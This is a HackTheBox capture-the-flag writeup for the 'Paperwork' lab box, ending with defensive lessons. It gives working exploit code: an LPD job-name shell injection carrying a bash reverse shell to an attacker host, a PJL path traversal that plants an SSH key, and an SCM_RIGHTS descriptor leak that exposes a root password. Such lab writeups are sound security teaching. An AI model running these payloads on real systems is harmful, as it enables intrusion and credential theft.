# Paperwork — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-LPD%20%7C%20PJL%20%7C%20Path%20Traversal%20%7C%20SCM__RIGHTS-red)

---

## Overview

Paperwork is an **Easy** Linux box from Season 11, themed around custom printer and spooler protocol implementations. The attack chain is a masterclass in abusing **trust boundaries between custom daemons**:

```
LPD command injection in server.py (port 1515) → reverse shell as lp
  └─► localhost JetDirect/PJL service (port 9100) → path traversal in _translate()
        └─► write SSH public key to archivist's authorized_keys → SSH as archivist → user flag
              └─► root-owned paperwork-daemon watches a writable log
                    └─► SCM_RIGHTS file descriptor leak → read admin password → root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="paperwork.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
nmap -p- -T4 --min-rate 1000 --open --max-retries 2 "$HOST" -oA tcp-ports
```

```text
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
1515/tcp open  ifor-protocol
```

Version scan:

```bash
nmap -sC -sV -p22,80,1515 -T4 "$HOST" -oA tcp-full
```

```text
22/tcp   open  ssh      OpenSSH 10.0p2 Ubuntu 5ubuntu5.4
80/tcp   open  http     nginx 1.28.0 (Ubuntu)
|_http-title: Intranet | Document Archiving Service
1515/tcp open  ifor-protocol?
| fingerprint-strings:
|   TerminalServer, TerminalServerCookie:
|_    Archive_Printer is ready and printing.
```

Three services. Port **1515** is the interesting one — the banner literally says **"Archive_Printer is ready and printing."** That's a custom **LPD (Line Printer Daemon)** service.

> **VPN note:** This box negotiates the large post-quantum `mlkem768x25519` SSH key exchange, whose oversized KEX packet can be black-holed by the VPN's default MTU. If SSH stalls, run `sudo ip link set dev tun0 mtu 1300` first.

---

## 2. Web Enumeration — The App Documents Its Own Attack Surface

```bash
curl -s http://$HOST/ | sed 's/<[^>]*>//g' | grep -v '^\s*$'
```

Key lines:

```text
Maintenance Advisory: Backend spooler PRN-ARCHIVE-01 management console is currently offline.
Manual ingestion remains active via the legacy gateway.
Compliance Level: RFC 1179
Target Queue: archive_intake
Internal Processor: paperwork-archive-v1.02 → /download/archive
```

- **RFC 1179** → the LPD protocol specification.
- **Target Queue:** `archive_intake` — the queue name we must use.
- **`/download/archive`** is not a binary — it's a **ZIP of the processor's source code**:

```bash
curl -s -o archive.zip http://$HOST/download/archive
unzip archive.zip -d src
# → src/server.py
```

The box literally handed over the source code of the vulnerable daemon.

---

## 3. Foothold — LPD Command Injection (Port 1515)

### 3.1 — Source Analysis

`src/server.py` is a hand-rolled RFC 1179 receiver. The critical line:

```python
subprocess.Popen(
    f"echo 'Archive:{job_name}' >> /tmp/archive.log",
    shell=True
)
```

The `job_name` comes from the **`J` record** of the LPD control file — a value the client fully controls. It is inserted into a quoted shell command executed with `shell=True`. A carefully placed single quote ends the string early and the rest is interpreted as a shell command.

> The LPD control file format has `H` (host), `P` (user), and `J` (job name) records. The `J` value is used as `job_name`.

### 3.2 — Exploit Script

Start a listener:

```bash
nc -lvnp "$LPORT"
```

Send a normal-looking LPD print job with the shell-quote breakout in the `J` record:

```python
#!/usr/bin/env python3
import socket

TARGET = "<TARGET_IP>"
PORT   = 1515
QUEUE  = "archive_intake"
LHOST  = "<LHOST>"
LPORT  = 4444

payload = f"'; bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1' ; echo '"
control_file = f"Hattacker\nProot\nJ{payload}\n"
data_file = "dummy\n"

s = socket.socket()
s.settimeout(10)
s.connect((TARGET, PORT))

# Start a print job for the valid queue
s.send(b"\x02" + QUEUE.encode() + b"\n")
assert s.recv(1024) == b"\x00", "Queue rejected"

# Send the control file
s.send(b"\x02" + str(len(control_file)).encode() + b" cfA001attacker\n")
s.recv(1024)
s.send(control_file.encode())
s.recv(1024)

# Send the data file
s.send(b"\x03" + str(len(data_file)).encode() + b" dfA001attacker\n")
s.recv(1024)
s.send(data_file.encode())
s.recv(1024)
s.close()
```

Run it:

```bash
python3 exploit_lpd.py
```

The resulting shell command is effectively:

```bash
echo 'Archive:'; bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' ; echo '' >> /tmp/archive.log
```

> **Note:** A spec-conformant LPD client never reaches the injectable line — the parser derives payload size from the first whitespace-separated token. Crafting a **non-conformant chunk** (size header as its own write, no filename) is what exposes the injection.

---

## 4. Post-Exploitation — From `lp` to `archivist`

### 4.1 — Local Enumeration

```bash
id
# uid=... (lp)
```

```bash
ss -lntp
```

```text
tcp  0  0 127.0.0.1:9100  0.0.0.0:*  LISTEN  -
tcp  0  0 127.0.0.1:1337  0.0.0.0:*  LISTEN  -
```

- **127.0.0.1:9100** — a local-only **JetDirect / PJL** service.
- **127.0.0.1:1337** — an internal web portal (red herring).

Find the service definition:

```bash
find / -iname '*jet*' 2>/dev/null
cat /etc/systemd/system/jetdirect.service
```

```text
User=archivist
ExecStart=/usr/bin/python3 /home/archivist/printer/jetdirect.py 9100
WorkingDirectory=/home/archivist/printer
```

The JetDirect service runs as **`archivist`** and listens on `127.0.0.1:9100`.

### 4.2 — PJL Enumeration

PJL (Printer Job Language) is an HP protocol with file-system commands: `FSDIRLIST`, `FSUPLOAD`, `FSDOWNLOAD`. Since `netcat` may not be installed, use bash's `/dev/tcp`:

```bash
exec 3<>/dev/tcp/127.0.0.1/9100
echo -e '@PJL INFO ID\r\n' >&3
cat <&3
```

```text
HP LASERJET 4ML
```

List the filesystem:

```bash
echo -e '@PJL FSDIRLIST NAME="0:\\" ENTRY=1 COUNT=999\r\n' >&3
cat <&3
```

```text
. TYPE=DIR
.. TYPE=DIR
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119
```

Download the source:

```bash
echo -e '@PJL FSUPLOAD NAME="0:\\jetdirect.py" OFFSET=0 SIZE=99999\r\n' >&3
cat <&3
```

### 4.3 — Path Traversal in `_translate()`

The critical function:

```python
def _translate(self, path):
    clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
    return os.path.normpath(os.path.join(self._root, clean))
```

It strips the `0:` volume prefix and leading slash, then calls `os.path.normpath()` — but **never rejects `..` sequences**. `normpath()` cleans a path but does not prove the result stays inside `self._root`. A path like `0:/../` escapes the printer directory.

The service root is `/home/archivist/printer/`, so traversal reaches `/home/archivist/`.

### 4.4 — Read the User Flag

```bash
python3 -c '
import socket
s = socket.create_connection(("127.0.0.1", 9100), timeout=3)
s.sendall(b"@PJL FSUPLOAD NAME=\"0:/../user.txt\"\r\n")
print(s.recv(8192).decode(errors="replace"))
s.close()
'
```

```text
<USER_FLAG>
```

### 4.5 — Write SSH Public Key

Generate a keypair:

```bash
ssh-keygen -t ed25519 -f archivist_key -N ""
```

Write the public key to `archivist`'s `authorized_keys` via `FSDOWNLOAD`:

```python
from pathlib import Path
import socket, time

key = Path("archivist_key.pub").read_bytes()
header = (
    f'@PJL FSDOWNLOAD NAME="0:/../.ssh/authorized_keys" '
    f'SIZE={len(key)}\r\n'
).encode()

with socket.create_connection(("127.0.0.1", 9100), timeout=3) as s:
    s.sendall(header)
    time.sleep(0.2)
    s.sendall(key)
    time.sleep(0.2)
    print(s.recv(4096).decode(errors="replace"))
```

> **Critical:** The custom service expects the header and file contents to arrive **separately**. Combining them into a single `sendall()` can result in a **zero-byte file** even though the client reports no error. Always verify the write by reading the file back.

SSH as `archivist`:

```bash
ssh -i archivist_key archivist@"$TARGET_IP"
```

---

## 5. User Flag

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 6. Privilege Escalation — SCM_RIGHTS File Descriptor Leak

### 6.1 — Process Enumeration

```bash
ps auxww | grep root
```

A root-owned daemon stands out:

```text
root  1499  ... /usr/bin/python3 /usr/bin/paperwork-daemon
```

Its source is readable:

```bash
cat /usr/bin/paperwork-daemon
```

### 6.2 — Source Analysis

```python
#!/usr/bin/python3
import socket, os, array, hashlib
import zipfile
import shutil

try:
    admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
except Exception:
    os._exit(1)

LOG_PATH = "/home/archivist/printer/logs/commands.log"

def get_admin_secret():
    data = os.pread(admin_fd, 1024, 0).decode().strip()
    if "ADMIN_PASSWORD=" in data:
        return data.split("ADMIN_PASSWORD=")[1].split("\n")[0]
    return data

def scan_for_malice():
    if not os.path.exists(LOG_PATH):
        return False
    with open(LOG_PATH, 'r') as f:
        content = f.read().upper()
    if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
        return True
    return False

def trigger_lockdown(conn):
    try:
        log_fd = os.open(LOG_PATH, os.O_RDONLY)
        evidence_bundle = array.array("i", [log_fd, admin_fd])
        msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
        conn.sendmsg(
            [msg],
            [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)]
        )
        # ... zip quarantine logic ...
    except:
        pass
```

**The weakness:** The daemon opens `/etc/paperwork/admin_pins.conf` as root at startup and keeps the file descriptor `admin_fd` open. When a "malicious" command is detected in the log, it sends **two file descriptors** over the Unix socket using **SCM_RIGHTS** — `log_fd` and the privileged `admin_fd`.

### 6.3 — Triggering the Leak

Check permissions:

```bash
ls -la ~/printer/logs/
ls -la /run/paperwork/
```

```text
-rw-rw-r-- 1 archivist archivist ... commands.log
srw-rw---- 1 root archivist ... /run/paperwork/mgmt.sock
```

`archivist` can write to `commands.log` and connect to the management socket.

Trigger the lockdown branch:

```bash
echo "FSQUERY" >> ~/printer/logs/commands.log
```

Receive the file descriptors:

```python
import array
import os
import socket

sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")

fds = []
try:
    message, ancillary, flags, address = sock.recvmsg(
        1024,
        socket.CMSG_SPACE(2 * array.array("i").itemsize)
    )
    print("[+] Response:", message.decode(errors="replace"))

    for level, kind, data in ancillary:
        if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
            received = array.array("i")
            usable = len(data) - (len(data) % received.itemsize)
            received.frombytes(data[:usable])
            fds.extend(received)

    if len(fds) < 2:
        raise RuntimeError(f"Expected two file descriptors, got {len(fds)}")

    admin_config = os.pread(fds[1], 1024, 0).decode(errors="replace").strip()
    print("[+] Admin configuration:")
    print(admin_config)
finally:
    for fd in fds:
        os.close(fd)
    sock.close()
```

```text
[+] Response: b'ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.'
[+] Received file descriptors: [4, 5]
[+] Admin configuration:
ADMIN_PASSWORD=<ADMIN_PASSWORD>
```

> **Why this bypasses permissions:** `os.pread` reads from an **already-open file descriptor**. The root daemon opened `/etc/paperwork/admin_pins.conf` earlier and handed its descriptor to our process. We never open the protected path by name — the kernel enforces permissions at `open()` time, not at `read()` time.

### 6.4 — Become Root

```bash
su -
# enter the recovered ADMIN_PASSWORD
id
# uid=0(root) gid=0(root) groups=0(root)
```

---

## 7. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 8. Lessons Learned

- **Input that looks like metadata can become shell syntax.** A print job name is not "code" — but when interpolated into a `subprocess.Popen(..., shell=True)` call, a single quote turns it into a command injection.
- **External scans miss localhost-only services.** Port 9100 was bound to `127.0.0.1` — invisible from outside, but reachable from any local shell. Always run `ss -lntp` / `netstat -tulnp` after getting a foothold.
- **`normpath()` is not a security boundary.** It cleans paths but does not verify that the result stays inside the allowed root. Always check `os.path.realpath(target).startswith(os.path.realpath(root))`.
- **Custom protocols need write verification.** The PJL `FSDOWNLOAD` handler silently produced a zero-byte file when the header and payload arrived in the same TCP write. Reading the file back before relying on it saved the exploit.
- **File descriptors carry access.** `SCM_RIGHTS` lets a root daemon hand its already-open privileged file descriptor to an unprivileged client. Permissions are enforced at `open()`, not at `read()`.
- **Security/monitoring code is attack surface too.** The "lockdown" branch was designed to *protect* the system — and it became the privilege-escalation primitive. A monitoring or incident-response path can introduce vulnerabilities if it trusts attacker-writable input or exposes privileged resources.

---

#
